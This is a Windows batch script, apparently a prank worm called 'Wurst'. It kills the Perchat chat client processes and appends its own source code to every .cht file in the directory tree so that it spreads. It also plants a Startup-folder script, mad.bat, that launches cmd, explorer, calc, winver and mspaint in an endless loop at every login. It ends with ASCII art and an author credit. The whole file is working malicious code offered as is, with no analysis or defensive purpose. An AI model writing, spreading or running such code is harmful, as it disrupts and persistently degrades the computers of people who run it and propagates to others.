@echo off
title Wurst
taskkill /f /im Perchat.exe
taskkill /f /im Perchat_Nova.exe
cls
for /r %%i in (*.cht) do (
echo: >> %%i
echo this is wurst, a cool program -Wurst %date% >> %%i 
echo check it out! -Wurst %date% >> %%i
type %0 >> %%i
echo: >> %%i
echo -Wurst %date% >> %%i 
echo: >> %%i)
echo @echo off > "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo :x >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo start cmd >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo start explorer >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo start calc >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo start winver >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo start mspaint >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
echo goto :x >> "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\mad.bat"
chcp 65001>nul
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣀⡀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠿⣿⠷⠶⠖⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣾⣿⣶⣄⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣧⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⢿⣿⣿⣿⣿⣿⠏⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣴⣶⣶⣤⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡀⠻⠿⢿⣿⣿⣿⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⣾⣿⣷⣶⣤⣾⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠀⢀⣠⡀⠲⢿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⣴⣿⣿⣿⣶⣤⣄⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⣿⣿⡿⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠠⢤⣴⡆⠈⠙⠛⠛⠛⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
echo ⠀⠀⠀⠈⠀⠀⠀⠀⠀⠀⠀⠀⠀
echo Wurst, written by House MD.
echo:
pause
